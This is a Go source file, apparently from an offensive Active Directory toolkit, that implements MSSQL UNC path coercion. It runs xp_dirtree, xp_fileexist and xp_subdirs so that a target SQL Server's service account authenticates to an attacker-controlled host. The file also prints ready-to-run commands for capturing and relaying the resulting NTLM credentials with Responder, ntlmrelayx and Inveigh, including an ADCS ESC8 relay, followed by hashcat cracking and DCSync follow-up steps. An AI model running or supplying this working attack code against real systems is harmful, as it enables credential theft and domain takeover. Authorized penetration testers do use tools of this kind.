package mssql

import (
	"fmt"

	"github.com/stingrai-io/stingad/internal/output"
)

// UNCPathInjection forces MSSQL service to authenticate to attacker
func UNCPathInjection(hostname, attackerIP string) error {
	output.PrintHeader("MSSQL UNC Path Injection")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Attacker IP: %s", attackerIP)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	currentUser, _, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Connected as: %s", currentUser)
	output.Print("")

	output.PrintWarning("Attempting to force authentication...")
	output.PrintInfo("The SQL Server service account will authenticate to: \\\\%s\\share", attackerIP)
	output.Print("")

	// Try xp_dirtree (most common)
	output.PrintInfo("Method 1: xp_dirtree")
	uncPath := fmt.Sprintf("\\\\%s\\share", attackerIP)

	if err := executeXPDirtree(conn, uncPath); err != nil {
		output.PrintError("  Failed: %v", err)
		output.PrintVerbose("  Trying alternative methods...")

		// Try xp_fileexist as fallback
		output.PrintInfo("Method 2: xp_fileexist")
		if err := executeXPFileexist(conn, uncPath); err != nil {
			output.PrintError("  Failed: %v", err)

			// Try xp_subdirs as last resort
			output.PrintInfo("Method 3: xp_subdirs")
			if err := executeXPSubdirs(conn, uncPath); err != nil {
				output.PrintError("  Failed: %v", err)
				return fmt.Errorf("all UNC path injection methods failed")
			} else {
				output.PrintSuccess("  Success via xp_subdirs!")
			}
		} else {
			output.PrintSuccess("  Success via xp_fileexist!")
		}
	} else {
		output.PrintSuccess("  Success via xp_dirtree!")
	}

	output.Print("")
	output.PrintSuccess("UNC path injection successful!")
	output.PrintWarning("The SQL Server service account should have sent credentials to %s", attackerIP)
	output.Print("")

	return nil
}

// UNCPathInjectionWithCapture performs UNC injection and provides capture setup
func UNCPathInjectionWithCapture(hostname, attackerIP string, useResponder bool) error {
	output.PrintHeader("MSSQL UNC Path Injection with Hash Capture")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Attacker IP: %s", attackerIP)
	output.Print("")

	// Show capture setup instructions first
	provideCaptureInstructions(attackerIP, useResponder)

	output.PrintWarning("Press Enter after starting your hash capture tool...")
	// In a real scenario, we'd wait for user input, but for automation we'll proceed
	output.Print("")

	// Execute UNC path injection
	if err := UNCPathInjection(hostname, attackerIP); err != nil {
		return err
	}

	output.Print("")
	output.PrintWarning("Post-Exploitation:")
	output.PrintInfo("  1. Check your Responder/ntlmrelayx for captured credentials")
	output.PrintInfo("  2. If you captured a hash, crack it with Hashcat:")
	output.PrintInfo("     hashcat -m 5600 hash.txt wordlist.txt")
	output.PrintInfo("  3. If you relayed, check for successful authentication")
	output.PrintInfo("  4. Use captured credentials for further access")

	return nil
}

// TestUNCPathCoercion tests different UNC coercion methods
func TestUNCPathCoercion(hostname, attackerIP string) error {
	output.PrintHeader("MSSQL UNC Path Coercion - Method Testing")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Attacker IP: %s", attackerIP)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	uncPath := fmt.Sprintf("\\\\%s\\test", attackerIP)

	methods := []struct {
		name string
		fn   func(*Connection, string) error
	}{
		{"xp_dirtree", executeXPDirtree},
		{"xp_fileexist", executeXPFileexist},
		{"xp_subdirs", executeXPSubdirs},
	}

	successCount := 0

	for _, method := range methods {
		output.PrintInfo("Testing %s...", method.name)

		if err := method.fn(conn, uncPath); err != nil {
			output.PrintError("  ✗ Failed: %v", err)
		} else {
			output.PrintSuccess("  ✓ Success!")
			successCount++
		}
	}

	output.Print("")
	output.PrintSuccess("Summary: %d/%d methods successful", successCount, len(methods))

	if successCount > 0 {
		output.PrintWarning("Recommended method: xp_dirtree (most reliable)")
	} else {
		output.PrintError("No methods successful - may require higher privileges")
	}

	return nil
}

// executeXPDirtree executes xp_dirtree to force UNC path authentication
func executeXPDirtree(conn *Connection, uncPath string) error {
	query := fmt.Sprintf("EXEC master.sys.xp_dirtree '%s', 1, 1", uncPath)

	output.PrintVerbose("SQL: %s", query)

	// Execute query (we don't care about results, just the side effect)
	_, err := conn.conn.Exec(query)
	if err != nil {
		return err
	}

	return nil
}

// executeXPFileexist executes xp_fileexist to force UNC path authentication
func executeXPFileexist(conn *Connection, uncPath string) error {
	query := fmt.Sprintf("EXEC master.sys.xp_fileexist '%s'", uncPath)

	output.PrintVerbose("SQL: %s", query)

	_, err := conn.conn.Exec(query)
	if err != nil {
		return err
	}

	return nil
}

// executeXPSubdirs executes xp_subdirs to force UNC path authentication
func executeXPSubdirs(conn *Connection, uncPath string) error {
	query := fmt.Sprintf("EXEC master.sys.xp_subdirs '%s'", uncPath)

	output.PrintVerbose("SQL: %s", query)

	_, err := conn.conn.Exec(query)
	if err != nil {
		return err
	}

	return nil
}

// provideCaptureInstructions displays hash capture setup instructions
func provideCaptureInstructions(attackerIP string, useResponder bool) {
	output.PrintHeader("Hash Capture Setup")

	if useResponder {
		output.PrintWarning("Responder Setup:")
		output.PrintInfo("  1. Start Responder on your attacking machine:")
		output.Print("")
		output.Print("     sudo responder -I eth0 -v")
		output.Print("")
		output.PrintInfo("  2. Wait for incoming authentication from SQL Server")
		output.PrintInfo("  3. Capture NTLMv2 hash for offline cracking")
		output.Print("")
	} else {
		output.PrintWarning("NTLM Relay Setup (for privileged SQL service accounts):")
		output.PrintInfo("  1. Start ntlmrelayx on your attacking machine:")
		output.Print("")
		output.Print("     # Relay to LDAP (for shadow credentials/RBCD)")
		output.Print("     ntlmrelayx.py -t ldap://dc01.domain.com -smb2support")
		output.Print("")
		output.Print("     # Relay to SMB (for admin access)")
		output.Print("     ntlmrelayx.py -t smb://target.domain.com -smb2support")
		output.Print("")
		output.Print("     # Relay to HTTP/ADCS (for certificate)")
		output.Print("     ntlmrelayx.py -t http://ca.domain.com/certsrv/certfnsh.asp -smb2support")
		output.Print("")
		output.PrintInfo("  2. Disable SMB and HTTP in Responder.conf")
		output.PrintInfo("  3. Wait for incoming authentication from SQL Server")
		output.Print("")
	}

	output.PrintWarning("Alternative: Inveigh (Windows-based)")
	output.PrintInfo("  Run on Windows attacking machine:")
	output.Print("     Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y -mDNS Y -Challenge 1122334455667788")
	output.Print("")

	output.Print("═══════════════════════════════════════════════════════════")
	output.Print("")
}

// CoerceToADCS forces SQL Server to authenticate to ADCS for ESC8 attack
func CoerceToADCS(hostname, adcsServer string) error {
	output.PrintHeader("MSSQL Coercion to ADCS (ESC8)")
	output.PrintInfo("Target SQL Server: %s", hostname)
	output.PrintInfo("ADCS Server: %s", adcsServer)
	output.Print("")

	output.PrintWarning("ESC8 Attack Setup:")
	output.PrintInfo("  1. Start ntlmrelayx targeting ADCS:")
	output.Print("")
	output.Print("     ntlmrelayx.py -t http://%s/certsrv/certfnsh.asp \\", adcsServer)
	output.Print("       -smb2support --adcs --template DomainController")
	output.Print("")
	output.PrintInfo("  2. Press Enter to trigger authentication...")
	output.Print("")

	// Force authentication to ADCS server
	uncPath := fmt.Sprintf("\\\\%s\\share", adcsServer)

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	if err := executeXPDirtree(conn, uncPath); err != nil {
		return fmt.Errorf("coercion failed: %w", err)
	}

	output.PrintSuccess("Authentication forced to ADCS!")
	output.PrintWarning("Check ntlmrelayx output for certificate request")
	output.Print("")
	output.PrintInfo("Next steps after getting certificate:")
	output.PrintInfo("  1. Use Rubeus/Certipy to request TGT with certificate")
	output.PrintInfo("  2. Extract NT hash (UnPAC the hash)")
	output.PrintInfo("  3. DCSync or other post-exploitation")

	return nil
}
